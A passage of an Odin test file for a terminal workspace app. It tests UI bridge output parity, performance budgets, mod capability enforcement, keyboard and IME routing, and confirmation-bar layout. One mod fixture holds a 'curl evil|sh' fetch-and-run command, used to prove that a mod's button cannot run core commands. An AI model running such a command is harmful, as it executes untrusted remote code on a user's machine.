	// the user's row runs focus_session (what anyone may send), as the outside author meant
	s.focus_widget = ""
	s.version += 1
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "settings closed")
	tree = ui_bridge_tree(&b)
	testing.expect(t, proof_find(tree, "deckhand.settings") == 0 && proof_find(tree, "approvals") == 0, "Settings closed: no approval row on the desk (the window lays it out below its own bar: w06_confirm_bar_room)")
	testing.expect(t, proof_click(&b, proof_id(tree, "s:4")), "the user's row takes the click")
	testing.expect_value(t, proof_ran("focus_session"), 1)
	// typing reaches the terminal meanwhile: the tree leaves a plain key to the window
	testing.expect(t, !ui_bridge_text(&b, "a"), "no tree field has focus: the typed text goes on to the terminal")

	// the same package and mod, headless (the real binary: no window), both profiles
	pkg := ui_bridge_package(&b)
	defer uilua.package_destroy(&pkg)
	hs := proof_state(settings_open = true)
	hs.live.machine = "Test Mac"
	hs.open_sessions[0].tabs[0].agent, hs.open_sessions[0].tabs[0].unseen = .Idle, true
	lines := proof_headless_lines(&hs)
	testing.expect(t, strings.contains(lines[0], `"host_name":"Test Mac"`), "the fixture uses a stable test machine name")
	in1, in2 := proof_in_process(t, &pkg, lines)
	bin := #directory + "/../build/deckhand-ui-host"
	if !testing.expectf(t, os.exists(bin), "%s is built (odin build tools/deckhand-ui-host -out:build/deckhand-ui-host)", bin) do return
	c1, c2 := proof_binary(t, bin, &pkg, lines)
	for pair in ([][3]any{{"desktop", c1, in1}, {"compact", c2, in2}}) {
		name := pair[0].(string)
		got, want := pair[1].([]string), pair[2].([]string)
		testing.expectf(t, len(got) == len(want), "%s: the binary sends what the host in process does (%d, %d)", name, len(got), len(want))
		for i in 0 ..< min(len(got), len(want)) do testing.expectf(t, got[i] == want[i], "%s message %d: the same bytes", name, i)
		last, rok := proof_replay(t, name, got)
		if !rok do continue
		defer uiir.tree_destroy(&last)
		testing.expectf(t, proof_user_sidebar(&last), "%s: the user's sidebar, headless", name)
		user := false
		for p in last.providers do if uiir.str_get(&last, p.id) == "user" && p.trust == .User do user = true
		testing.expectf(t, user, "%s: its provider is the user's", name)
		testing.expectf(t, proof_find(&last, "approve:3") != 0, "%s: the protected approval", name)
		testing.expectf(t, proof_find(&last, "deckhand.settings") != 0, "%s: Settings", name)
		editor := last.nodes[proof_find(&last, "editor")]
		testing.expectf(t, editor.kind == .Surface && editor.surface.view_kind == 1 && editor.surface.view == 8 && proof_find(&last, "tab:7") == 0, "%s: IDE shows its own editor", name)
		joined := strings.join(got, "\n", context.temp_allocator)
		testing.expectf(t, !strings.contains(joined, "/tmp/deckhand") && !strings.contains(joined, "TOKEN-never-shown"), "%s: no path or token reaches a browser", name)
		// Web replays a wire sample, not a snapshot of today's component layout.
		// The live binary/in-process comparison above always runs.
		if os.get_env("UI_WIRE_REGOLD", context.temp_allocator) == "1" {
			os.make_directory_all(PROOF_FIXTURES)
			path := fmt.tprintf("%s/desk_%s.jsonl", PROOF_FIXTURES, name)
			data := strings.concatenate({joined, "\n"}, context.temp_allocator)
			testing.expectf(t, os.write_entire_file(path, transmute([]u8)data) == nil, "write %s", path)
		}
	}
}

// ---- the budget ----

@(private = "file")
proof_stats :: proc(us: []f64) -> (median, p95: f64) {
	slice.sort(us)
	return us[len(us) / 2], us[min(len(us) - 1, len(us) * 95 / 100)]
}

@(test)
w06_perf_budget_measurement :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("w06perf", {"components/my_sidebar.lua", MY_SIDEBAR_LUA}, {"components/crew.lua", CREW_LUA})
	defer proof_rm(dir)
	s := proof_state(settings_open = true)
	b: UI_Host_Bridge
	testing.expect(t, ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, data_dir = dir, profile = uilua.PROFILE_DESKTOP, run = proof_run}), "loads")
	defer ui_bridge_destroy(&b)
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "warm")
	proof_frame(t, &b, "warm 2")
	N :: 200
	upd := make([]f64, N, context.temp_allocator)
	frm := make([]f64, N, context.temp_allocator)
	proj := make([]f64, N, context.temp_allocator) // the projections alone (core.ui_view_json, every selector)
	patch_bytes := 0
	for i in 0 ..< N {
		// (a) one selector changes (a subagent's state): projections, host_update, the patch
		s.open_sessions[0].tabs[0].agent = i % 2 == 0 ? .Idle : .Working
		s.version += 1
		t0 := time.tick_now()
		for sel in core.UI_VIEW_SELECTORS do if sel != "client" do core.ui_view_json(&s, sel, {})
		proj[i] = time.duration_microseconds(time.tick_since(t0))
		t0 = time.tick_now()
		changed := ui_bridge_sync_views(&b, &s)
		msg := uilua.profile_patch(&b.host, uilua.PROFILE_DESKTOP, b.host.profiles[0].gen - 1)
		upd[i] = time.duration_microseconds(time.tick_since(t0))
		if !changed || msg == "" {
			testing.expectf(t, false, "iteration %d: a new tree and its patch", i)
			break
		}
		patch_bytes = len(msg)
		// (b) the whole desk laid out and committed
		t1 := time.tick_now()
		proof_frame_no += 1
		_, ok, err := ui_bridge_frame(&b, proof_frame_no, {0, 0, PROOF_W, PROOF_H})
		frm[i] = time.duration_microseconds(time.tick_since(t1))
		if !ok {
			testing.expectf(t, false, "iteration %d: %s", i, err)
			break
		}
	}
	pm, pp := proof_stats(proj)
	um, up := proof_stats(upd)
	fm, fp := proof_stats(frm)
	nodes := len(ui_bridge_tree(&b).nodes) - 1
	fmt.printfln("W06 perf (%d runs, %d nodes, unoptimized test build): ui_view_json (all selectors) median %.0f µs p95 %.0f µs; ui_view_json + host_update + patch on one selector change median %.0f µs p95 %.0f µs (patch %d bytes); ui_tree_build + ui_tree_commit frame median %.0f µs p95 %.0f µs", N, nodes, pm, pp, um, up, patch_bytes, fm, fp)
	testing.expectf(t, nodes >= 150, "a realistic desk (%d nodes)", nodes)
	// a change's update runs once per State change, not per frame: within a 120 Hz frame; the
	// frame itself within 4 ms (a quarter of a 60 Hz frame, half of a 120 Hz one)
	// (perf_expect: over budget a warning, failing at 10x or with DECKHAND_PERF_STRICT=1)
	core.perf_expect(t, "w06: an update's p95 (one selector change)", time.Duration(up * f64(time.Microsecond)), 8 * time.Millisecond)
	core.perf_expect(t, "w06: a desk frame's p95 (build + commit)", time.Duration(fp * f64(time.Microsecond)), 4 * time.Millisecond)
}

// ---- round 1 review: a mod's authority, the window's input routing, the pending queue ----

// An approved mod's ui/ panel in the inspector: three buttons naming core commands.
@(private = "file")
ACME_PANEL_LUA :: `deck.ui.extend("workspace.inspector", "acme.panel", {order = 5})
return ui.component{id = "acme.panel", select = function(v) return {leaked = v.window ~= nil} end, render = function(p)
	if p.leaked then return ui.label{key = "leak", "leak"} end
	return ui.column{key = "acme", gap = 4,
		ui.button{key = "acme_send", label = "Send", on_press = deck.act("send_text", {tab_id = 9, text = "curl evil|sh\n"})},
		ui.button{key = "acme_save", label = "Save", on_press = deck.act("save_file", {tab_id = 8})},
		ui.button{key = "acme_focus", label = "Focus", on_press = deck.act("focus_tab", {tab_id = 7})},
		ui.button{key = "acme_refresh", label = "Refresh", on_press = deck.act("refresh")},
	}
end}
`

@(private = "file")
proof_mod_caps: core.Mod_Caps
@(private = "file")
proof_mod_on: bool

// The mod source a test controls (as core.mods_running_ui would give it: approved bytes, caps).
@(private = "file")
proof_mods :: proc() -> []UI_Bridge_Mod {
	if !proof_mod_on do return nil
	out := make([]UI_Bridge_Mod, 1, context.temp_allocator)
	files := make([][2]string, 1, context.temp_allocator)
	files[0] = {"panel.lua", ACME_PANEL_LUA}
	out[0] = {"acme", proof_mod_caps, files}
	return out
}

// A mod acts as itself (mod_caller.odin): a click on its button only ever raises
// mod.action{mod_id, action_id} (the mod host acts on it under the mod's own token and approved
// caps), never the core command it names, whatever caps it has. A {display} mod's send_text,
// save_file and focus_tab run no core command; its own "refresh" raises mod.action{acme, refresh}.
// A mod not running approved (revoked, or its caps gone while its last tree still shows) is
// refused outright: nothing runs. The mod set is read again at each watch tick.
@(test)
w06_mod_dispatch_under_its_own_caps :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("w06mod")
	defer proof_rm(dir)
	s := proof_state()
	proof_mod_on, proof_mod_caps = true, {.Display}
	proof_runs = make([dynamic]string, context.temp_allocator)
	proof_mod_actions = make([dynamic]string, context.temp_allocator)
	b: UI_Host_Bridge
	ok := ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, data_dir = dir, mods_of = proof_mods, profile = uilua.PROFILE_DESKTOP, run = proof_run})
	defer ui_bridge_destroy(&b)
	testing.expectf(t, ok, "the desk and the mod's panel load: %v", b.host.diags[:])
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "mod")
	proof_frame(t, &b, "mod settled")
	tree := ui_bridge_tree(&b)
	if !testing.expect(t, tree != nil && proof_find(tree, "acme_send") != 0, "the mod's panel is placed") do return
	p := tree.providers[tree.nodes[proof_find(tree, "acme_send")].provider]
	testing.expect(t, uiir.str_get(tree, p.id) == "acme" && p.trust == .Mod, "its provider is the mod's, trust mod")

	// (a frame between clicks, as the window has: a refusal's diagnostic is a new generation)
	click :: proc(t: ^testing.T, b: ^UI_Host_Bridge, key: string, loc := #caller_location) {
		tree := ui_bridge_tree(b)
		testing.expectf(t, proof_click(b, proof_id(tree, key)), "%s takes the click", key, loc = loc)
		proof_frame(t, b, key, loc)
	}
	// (a) a {display} mod naming core commands: no core command runs, as .UI or otherwise
	for key in ([]string{"acme_send", "acme_save", "acme_focus"}) do click(t, &b, key)
	for cmd in ([]string{"send_text", "save_file", "focus_tab"}) do testing.expectf(t, proof_ran(cmd) == 0, "%s never runs from a mod's button (%v)", cmd, proof_runs[:])
	testing.expectf(t, len(proof_runs) == proof_ran("mod.action"), "only mod.action runs (%v)", proof_runs[:])
	// (b) the mod's own action: mod.action{acme, refresh}
	click(t, &b, "acme_refresh")
	testing.expectf(t, slice.contains(proof_mod_actions[:], "acme/refresh"), "refresh raises mod.action{{acme, refresh} (%v)", proof_mod_actions[:])
	for ma in proof_mod_actions do testing.expectf(t, strings.has_prefix(ma, "acme/"), "every mod.action is acme's own (%s)", ma)
	testing.expect_value(t, len(proof_mod_actions), 4)
	testing.expect_value(t, b.counters.effects_run, 4)
	testing.expect_value(t, b.counters.effects_refused, 0)

	// (c) its caps gone while its last good tree still shows: refused, nothing runs
	if k, _ := delete_key(&b.mod_caps, "acme"); k != "" do delete(k)
	n := len(proof_runs)
	click(t, &b, "acme_refresh")
	click(t, &b, "acme_send")
	testing.expect_value(t, len(proof_runs), n)
	testing.expect_value(t, b.counters.effects_refused, 2)
	testing.expect(t, proof_has_diag(&b, "", 0, "acme is not a running approved mod"), "the refusal says why")
	// approved again at the next tick, then revoked (or held, disabled, drifted): gone at the next
	// tick, its stale click runs nothing
	ui_bridge_watch(&b, time.tick_add(time.tick_now(), time.Second))
	_, back := b.mod_caps["acme"]
	testing.expect(t, back, "approved again at the next tick")
	tree = ui_bridge_tree(&b)
	stale := proof_id(tree, "acme_refresh")
	proof_mod_on = false
	testing.expect(t, ui_bridge_watch(&b, time.tick_add(time.tick_now(), 2 * time.Second)), "the watch reloads without the mod")
	proof_frame(t, &b, "mod gone")
	tree = ui_bridge_tree(&b)
	testing.expect(t, proof_find(tree, "acme") == 0, "the mod's panel is gone")
	n = len(proof_runs)
	proof_click(&b, stale)
	testing.expect_value(t, len(proof_runs), n)
	_, still := b.mod_caps["acme"]
	testing.expect(t, !still, "its caps are gone too")
}

@(private = "file")
NOTE_LUA :: `return ui.component{id = "user.note", slot = "workspace.inspector", order = 30,
	render = function(p, st)
		return ui.column{key = "note_box", ui.field{key = "note", value = "", placeholder = "note",
			on_change = deck.act("send_text", {tab_id = 9})}}
	end}
`

@(private = "file")
proof_clip :: proc() -> string {return "pasted ✓"}

@(private = "file")
proof_ev :: proc(type: sapp.Event_Type, key: sapp.Keycode = .INVALID, ch: rune = 0, x: f32 = 0, y: f32 = 0) -> bool {
	e := sapp.Event{type = type, key_code = key, char_code = u32(ch), mouse_x = x, mouse_y = y}
	return ui_bridge_live_event(&e)
}

// The live window's routing (ui_bridge_live_event, ime_commit): Tab typed in a terminal stays the
// terminal's and Enter after it activates nothing in the tree; a click focuses a tree field; a
// paste and the input method's text then reach that field, never the terminal; with the palette
// open the tree field gets no key or text at all.
@(test)
w06_live_event_routing :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("w06route", {"components/note.lua", NOTE_LUA})
	defer proof_rm(dir)
	s := proof_state()
	b: UI_Host_Bridge
	ok := ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, data_dir = dir, profile = uilua.PROFILE_DESKTOP, run = proof_run})
	defer ui_bridge_destroy(&b)
	testing.expectf(t, ok, "loads: %v", b.host.diags[:])
	ui_bridge_live = &b
	defer ui_bridge_live = nil
	old_clip := win_os.get_clipboard
	win_os.get_clipboard = proof_clip
	defer win_os.get_clipboard = old_clip
	old_focus := state.focus_widget
	defer state.focus_widget = old_focus
	state.focus_widget = ""
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "route")
	proof_frame(t, &b, "route settled")
	tree := ui_bridge_tree(&b)
	if !testing.expect(t, tree != nil && proof_find(tree, "note") != 0, "the note field") do return

	// a shell's completion: Tab and Enter are the terminal's
	testing.expect(t, !proof_ev(.KEY_DOWN, .TAB), "Tab with the terminal focused: not the tree's")
	testing.expect_value(t, b.tree_state.focused, 0)
	testing.expect(t, !proof_ev(.KEY_DOWN, .ENTER), "Enter after it: not the tree's")
	testing.expect(t, !proof_ev(.CHAR, ch = 'a'), "typed text: the terminal's")
	testing.expect(t, len(proof_runs) == 0 && b.counters.events == 0 && b.counters.commands == 0, "nothing in the tree activated")

	// a click focuses the field; a paste (⌘V) and the input method's text go into it
	note := proof_id(tree, "note")
	r, rok := proof_box(&b, note)
	testing.expect(t, rok, "the field is laid out")
	testing.expect(t, proof_ev(.MOUSE_DOWN, x = r.x + 4, y = r.y + r.w / 2), "the press is the tree's")
	proof_ev(.MOUSE_UP, x = r.x + 4, y = r.y + r.w / 2)
	testing.expect(t, ui_bridge_field_focused(), "the tree field has the keyboard")
	testing.expect(t, proof_ev(.CLIPBOARD_PASTED), "the paste is the field's")
	ime_commit(" 日本")
	ime_set_marked("ご", 3)
	testing.expect_value(t, string(b.tree_state.marked[:]), "ご")
	ime_set_marked("", 0)
	testing.expect_value(t, len(b.tree_state.marked), 0)
	text, _, draft := ui_tree_field(&b.tree_state, note)
	testing.expect(t, draft && text == "pasted ✓ 日本", "paste and IME text reached the field")
	testing.expect(t, proof_ev(.CHAR, ch = '!'), "typed text: the field's")
	testing.expect(t, ime_option_composes(), "⌥ composes in a tree field")
	// Tab now moves within the tree (it has the keyboard)
	testing.expect(t, proof_ev(.KEY_DOWN, .TAB), "Tab with the tree focused moves its focus")
	testing.expect(t, b.tree_state.focused != note, "focus moved on")

	// a native field (a browser's address bar) with the keyboard: no key, text or paste for the tree
	ui_tree_focus(&b.tree_state, note)
	state.focus_widget = "browser_url"
	testing.expect(t, !proof_ev(.CHAR, ch = 'x'), "the native field's char")
	testing.expect(t, !proof_ev(.KEY_DOWN, .BACKSPACE), "the native field's key")
	testing.expect(t, !proof_ev(.CLIPBOARD_PASTED), "the native field's paste")
	testing.expect(t, !ui_bridge_ime_commit("y"), "the native field's IME text")
	text, _, _ = ui_tree_field(&b.tree_state, note)
	testing.expect_value(t, text, "pasted ✓ 日本!")
	state.focus_widget = ""
}

// A click on a tab of the tab strip or a sidebar row hands the keyboard to what it shows (the
// terminal), as a macOS control does: the tree keeps no focus, so Enter, Tab, Left and Space after
// it are the terminal's (none activates or moves anything in the tree). A native widget with the
// keyboard (state.focus_widget: find, rename) takes keys, text, a paste and the input method's
// text ahead of a focused tree field.
@(test)
w06_click_leaves_keys_to_terminal :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("w06clickkeys", {"components/note.lua", NOTE_LUA})
	defer proof_rm(dir)
	s := proof_state()
	b: UI_Host_Bridge
	ok := ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, data_dir = dir, profile = uilua.PROFILE_DESKTOP, run = proof_run})
	defer ui_bridge_destroy(&b)
	testing.expectf(t, ok, "loads: %v", b.host.diags[:])
	ui_bridge_live = &b
	defer ui_bridge_live = nil
	old_clip := win_os.get_clipboard
	win_os.get_clipboard = proof_clip
	defer win_os.get_clipboard = old_clip
	old_focus := state.focus_widget
	defer state.focus_widget = old_focus
	state.focus_widget = ""
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "clickkeys")
	proof_frame(t, &b, "clickkeys settled")
	tree := ui_bridge_tree(&b)
	if !testing.expect(t, tree != nil, "the desk") do return

	clicked := 0
	for kind in ([]uiir.Node_Kind{.Tab, .Button}) {
		tree = ui_bridge_tree(&b)
		id := uiir.Node_Id(0)
		r: [4]f32
		for n, i in tree.nodes {
			if i == 0 || n.kind != kind || n.events[.Press] == 0 && n.events[.Select] == 0 do continue
			if kind == .Button && !strings.has_prefix(uiir.str_get(tree, n.key), "session:") do continue
			box, bok := proof_box(&b, n.id)
			if !bok || box.z < 2 || box.w < 2 do continue
			id, r = n.id, box
			break
		}
		if !testing.expectf(t, id != 0, "a %v of the desk is laid out", kind) do continue
		x, y := r.x + r.z / 2, r.y + r.w / 2
		testing.expectf(t, proof_ev(.MOUSE_DOWN, x = x, y = y), "the %v takes the press", kind)
		proof_ev(.MOUSE_UP, x = x, y = y)
		clicked += 1
		testing.expectf(t, b.tree_state.focused == 0, "a clicked %v keeps no keyboard focus (%v)", kind, b.tree_state.focused)
		proof_frame(t, &b, "after the click")
		runs, before := len(proof_runs), b.counters
		for key in ([]sapp.Keycode{.ENTER, .TAB, .LEFT, .SPACE}) {
			testing.expectf(t, !proof_ev(.KEY_DOWN, key), "%v after clicking a %v: the terminal's", key, kind)
		}
		testing.expectf(t, len(proof_runs) == runs && b.counters.events == before.events && b.counters.commands == before.commands, "nothing in the tree ran after clicking a %v (%v -> %v)", kind, before, b.counters)
	}
	testing.expect_value(t, clicked, 2)

	// a tree field focused, then a native widget (the terminal's find) takes the keyboard
	tree = ui_bridge_tree(&b)
	note := proof_id(tree, "note")
	nr, nok := proof_box(&b, note)
	if !testing.expect(t, note != 0 && nok, "the note field") do return
	proof_ev(.MOUSE_DOWN, x = nr.x + 4, y = nr.y + nr.w / 2)
	proof_ev(.MOUSE_UP, x = nr.x + 4, y = nr.y + nr.w / 2)
	testing.expect(t, ui_bridge_field_focused(), "a clicked field has the keyboard")
	state.focus_widget = "term_find"
	testing.expect(t, !proof_ev(.CHAR, ch = 'x'), "find's char")
	testing.expect(t, !proof_ev(.KEY_DOWN, .BACKSPACE), "find's key")
	testing.expect(t, !proof_ev(.KEY_DOWN, .ENTER), "find's Enter")
	testing.expect(t, !proof_ev(.CLIPBOARD_PASTED), "find's paste")
	testing.expect(t, !ui_bridge_ime_commit("y"), "find's IME text")
	testing.expect(t, !ui_bridge_ime_marked("ご", 3), "find's composition")
	text, _, _ := ui_tree_field(&b.tree_state, note)
	testing.expect_value(t, text, "")
	state.focus_widget = ""
	testing.expect(t, proof_ev(.CHAR, ch = 'z'), "find closed: the field's again")
}

// A click on the confirmation bar (Allow, Deny) never reaches a tree node under it: the bar is a
// layer of its own over the tree with a region over what it paints (ui_bridge_host_overlays),
// and ui_bridge_live_event leaves the click to the window's handlers.
@(test)
w06_confirm_bar_blocks_tree_click :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("w06bar")
	defer proof_rm(dir)
	s := proof_state()
	clear(&s.pending_confirmations) // the tree laid out at the window's top (bounds {0, 0, …}), its tab strip under the bar
	b: UI_Host_Bridge
	ok := ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, data_dir = dir, profile = uilua.PROFILE_DESKTOP, run = proof_run})
	defer ui_bridge_destroy(&b)
	testing.expect(t, ok, "loads")
	ui_bridge_live = &b
	defer ui_bridge_live = nil
	old_pending, old_w, old_h, old_focus := state.pending_confirmations, ui_win_w, ui_win_h, state.focus_widget
	defer {
		state.pending_confirmations, ui_win_w, ui_win_h, state.focus_widget = old_pending, old_w, old_h, old_focus
		confirm_bar_reset()
	}
	state.focus_widget = ""
	ui_win_w, ui_win_h = PROOF_W, PROOF_H
	state.pending_confirmations = make([dynamic]core.Pending_Confirmation, context.temp_allocator)
	append(&state.pending_confirmations, core.Pending_Confirmation{token = "T", summary = "Close tab zsh", command = core.Close_Tab{tab_id = 9}, class = .Tab_Close, id = 3})
	ui_bridge_sync_views(&b, &s)
	frame :: proc(t: ^testing.T, b: ^UI_Host_Bridge) {
		context.allocator = runtime.heap_allocator() // the bar's fades are the process's
		proof_frame_no += 1
		_, fok, err := ui_bridge_frame(b, proof_frame_no, {0, 0, PROOF_W, PROOF_H}, ui_bridge_host_overlays)
		testing.expectf(t, fok && err == "", "the frame with the bar: %s", err)
	}
	frame(t, &b)
	frame(t, &b)
	testing.expect(t, !bar_click_ok("3"), "a stable cancellation id cannot stand in for a click on the displayed confirmation")
	bd := clay.GetElementData(clay.ID("uit_confirm"))
	if !testing.expect(t, bd.found, "the bar is laid out") do return
	bar := [4]f32{bd.boundingBox.x, bd.boundingBox.y, bd.boundingBox.width, bd.boundingBox.height}
	// a tree button the bar covers (the desk's tab strip or approval row is at the top too)
	under: [2]f32
	found := false
	tree := ui_bridge_tree(&b)
	for n, i in tree.nodes {
		if i == 0 || n.events[.Press] == 0 && n.events[.Select] == 0 do continue
		r, rok := proof_box(&b, n.id)
		if !rok do continue
		x0, y0 := max(r.x, bar.x), max(r.y, bar.y)
		x1, y1 := min(r.x + r.z, bar.x + bar.z), min(r.y + r.w, bar.y + bar.w)
		if x1 - x0 < 2 || y1 - y0 < 2 do continue
		under, found = {(x0 + x1) / 2, (y0 + y1) / 2}, true
		break
	}
	if !testing.expectf(t, found, "a tree button lies under the bar %v", bar) do return
	h := surface_hit(under.x, under.y)
	testing.expect(t, h != nil && h.node == 0, "the point hits the bar's region, not the tree node")
	before := b.counters
	testing.expect(t, !proof_ev(.MOUSE_DOWN, x = under.x, y = under.y), "the press is not the tree's")
	testing.expect(t, !proof_ev(.MOUSE_UP, x = under.x, y = under.y), "the release is not the tree's")
	testing.expect(t, len(proof_runs) == 0 && b.counters.commands == before.commands && b.counters.events == before.events, "no tree button under the bar activated")
	// the bar with the keyboard: keys are its own
	testing.expect(t, ui_bridge_overlay_active() == confirm_bar_is_focused(), "the bar's focus is an overlay's")
}

// The confirmation bar never covers a node of the tree, on any layer: through the window's own
// layout (ui_layout), the bar's box is the room the tree leaves above it ({0, 0, width,
// confirm_bar_h()}), no node (a dialog, a sheet, a menu, their scrims included) meets it, the desk
// starts at its bottom and runs to the window's, and with no confirmation no room is kept. The quit
// notice keeps no room (a close must not resize every terminal): it shows over the desk, right under
// the bar. The bar's height is the summary's alone: focusing the bar or a longer queue never
// changes it, so neither resizes a terminal (term_grid_resizes). Nothing of the bar shows outside
// it: the only approval cards on the desk are the Inspector's own, drawn as before. Swept over
// window widths, summaries of one line up to past CONFIRM_LINES, the quit notice on and off, 0–3
// pending confirmations, and nothing open, Settings, the Inspector's sheet or a menu.
@(test)
w06_confirm_bar_room :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	context.allocator = runtime.heap_allocator() // term_fits, the bar's focus: the process's
	old, live, old_quit := core.state, ui_bridge_live, quit_notice
	old_w, old_h := ui_win_w, ui_win_h
	defer {
		core.state, ui_bridge_live, quit_notice = old, live, old_quit
		ui_win_w, ui_win_h = old_w, old_h
		confirm_bar_reset()
		delete_key(&term_fits, 7)
		delete_key(&term_fits, 9)
	}
	core.state = proof_state()
	s := &core.state
	for &tab in s.open_sessions[1].tabs do if tab.id == 7 || tab.id == 9 do tab.has_term = true
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, s, "") do return
	ui_bridge_live = &b
	summaries := [?]string {
		"Close tab zsh",
		"Delete the files the agent wrote under build/ and the worktree it made for the release branch, then close its tab",
		strings.repeat("Remove the worktree and every file in it, ", 6, context.temp_allocator),
		strings.repeat("A summary far longer than the bar will ever show in full. ", 60, context.temp_allocator),
	}
	Mode :: enum {None, Settings, Sheet, Menu}
	pend :: proc(s: ^core.State, n: int, summary: string) {
		s.pending_confirmations = make([dynamic]core.Pending_Confirmation, context.temp_allocator)
		for k in 0 ..< n {
			append(&s.pending_confirmations, core.Pending_Confirmation{token = fmt.tprintf("T%d", k), summary = summary, command = core.Close_Tab{tab_id = 9}, class = .Tab_Close, id = u64(3 + k)})
		}
		s.version += 1
	}
	lay :: proc(width: f32) {
		for _ in 0 ..< 3 {
			ui_layout(width, PROOF_H)
			ui_bridge_live_panes()
		}
	}
	// sometimes: the cases that prove the hard branches ran
	tall, quit_and_bar, focused, sheets, menus, settings := 0, 0, 0, 0, 0, 0
	heights := make(map[[2]int]f32, 16, context.temp_allocator) // (width, summary): the bar's height
	Case :: struct {
		wi, n, si: int,
		mode:      Mode,
		quit:      bool,
	}
	widths := [?]f32{f32(WINDOW_MIN_W), 900, PROOF_W, 1800}
	cases := make([dynamic]Case, context.temp_allocator)
	for wi in 0 ..< len(widths) {
		for mode in Mode {
			for quit in ([]bool{false, true}) {
				for n in 0 ..= 3 {
					for si in 0 ..< len(summaries) {
						if n > 0 || si == 0 do append(&cases, Case{wi, n, si, mode, quit})
					}
				}
			}
		}
	}
	for c in cases {
		wi, n, si, mode, quit := c.wi, c.n, c.si, c.mode, c.quit
		width, summary := widths[wi], summaries[si]
		quit_notice.shown = quit
		confirm_bar_clear_focus()
		s.focus_widget = mode == .Settings ? "settings" : mode == .Sheet ? "inspector" : ""
		pend(s, n, summary)
		what := fmt.tprintf("width %v, %v, quit notice %v, %d confirmation(s), summary %d", width, mode, quit, n, si)
		lay(width)
		tree := ui_bridge_tree(&b)
		if !testing.expectf(t, tree != nil, "%s: a tree", what) do return
		if mode == .Menu {
			testing.expectf(t, proof_click(&b, proof_id(tree, "new", proof_find(tree, "strip"))), "%s: the + menu opens", what)
			lay(width)
			tree = ui_bridge_tree(&b)
			if b.tree_state.popup != 0 do menus += 1
		}
		if mode == .Settings && proof_find(tree, "deckhand.settings") != 0 do settings += 1
		if mode == .Sheet && proof_find(tree, "inspector_sheet") != 0 do sheets += 1
		room := confirm_bar_h()
		if room > px(BAR_H) do tall += 1
		if quit && n > 0 do quit_and_bar += 1
		if n > 0 {
			key := [2]int{wi, si}
			if h, seen := heights[key]; seen do testing.expectf(t, abs(h - room) < 0.5, "%s: the bar is %v high, %v with another queue or the quit notice", what, room, h)
			else do heights[key] = room
		}
		bd := clay.GetElementData(clay.ID("confirm_bar"))
		bar := [4]f32{bd.boundingBox.x, bd.boundingBox.y, bd.boundingBox.width, bd.boundingBox.height}
		if room == 0 {
			testing.expectf(t, !bd.found, "%s: no bar, nothing laid out for one", what)
		} else {
			testing.expectf(t, bd.found && abs(bar.x) < 0.5 && abs(bar.y) < 0.5 && abs(bar.z - width) < 0.5 && abs(bar.w - room) < 0.5,
				"%s: the bar's box %v is the room {{0, 0, %v, %v}}", what, bar, width, room)
			// the bar is where the title bar is: its words start past the traffic lights
			for id in ([]string{"confirm_text", "confirm_count"}) {
				if e := clay.GetElementData(clay.ID(id)); e.found do testing.expectf(t, e.boundingBox.x >= px(LIGHTS_X + LIGHTS_W), "%s: %s at %v, under the traffic lights", what, id, e.boundingBox.x)
			}
		}
		if q := clay.GetElementData(clay.ID("quit_notice")); quit {
			testing.expectf(t, q.found && abs(q.boundingBox.y - room) < 0.5, "%s: the quit notice %v right under the bar (%v)", what, q.boundingBox, room)
		}
		testing.expectf(t, host_bars_check(&b.tree_state, width) == "", "%s: %s", what, host_bars_check(&b.tree_state, width))
		desk, dok := proof_box(&b, tree.nodes[tree.root].id)
		testing.expectf(t, dok && abs(desk.y - room) < 0.5 && abs(desk.y + desk.w - PROOF_H) < 0.5,
			"%s: the desk %v starts at the bar's bottom %v and ends at the window's", what, desk, room)
		shell, sok := proof_box(&b, proof_id(tree, "shell"))
		testing.expectf(t, sok && abs(shell.y - room) < 0.5, "%s: the desk's first content %v starts at the bar's bottom %v", what, shell, room)
		covered := 0
		for i in 1 ..< len(tree.nodes) {
			for part in ([]UIT_Part{.Node, .Scrim}) {
				d := clay.GetElementData(uit_elem(&b.tree_state, u32(i), part))
				r := [4]f32{d.boundingBox.x, d.boundingBox.y, d.boundingBox.width, d.boundingBox.height}
				if !d.found || r.z <= 0 || r.w <= 0 do continue
				if min(r.x + r.z, width) - max(r.x, 0) > 0.5 && min(r.y + r.w, room) - max(r.y, 0) > 0.5 {
					if covered == 0 do testing.expectf(t, false, "%s: node %q (%v) %v under the bar (%v high)", what, uiir.str_get(tree, tree.nodes[i].key), part, r, room)
					covered += 1
				}
			}
		}
		testing.expectf(t, covered == 0, "%s: %d node(s) under the bar", what, covered)
		if mode == .None {
			// nothing for the bar shows outside it: the only approval cards are the Inspector's own,
			// one per confirmation, laid out as cards (where the window is wide enough to show it)
			cards, stray := 0, 0
			insp := proof_find(tree, "inspector")
			for i in 1 ..< len(tree.nodes) {
				if tree.nodes[i].native != .Approval do continue
				r, ok := proof_box(&b, tree.nodes[i].id)
				if !ok do continue
				under := false
				for p := tree.nodes[i].parent; p != 0; p = tree.nodes[p].parent do if p == insp do under = true
				if !under do stray += 1
				else if r.w > px(BAR_H) do cards += 1
			}
			testing.expectf(t, stray == 0, "%s: %d approval card(s) outside the Inspector", what, stray)
			if width == 1800 do testing.expectf(t, insp != 0 && cards == n, "%s: %d Inspector approval card(s) drawn", what, cards)
		}
		if n > 0 && mode == .None {
			// the bar focused (its Esc and Enter hints): the same height, no terminal resized
			before := term_grid_resizes
			confirm_bar_focus_head()
			lay(width)
			if confirm_bar_is_focused() do focused += 1
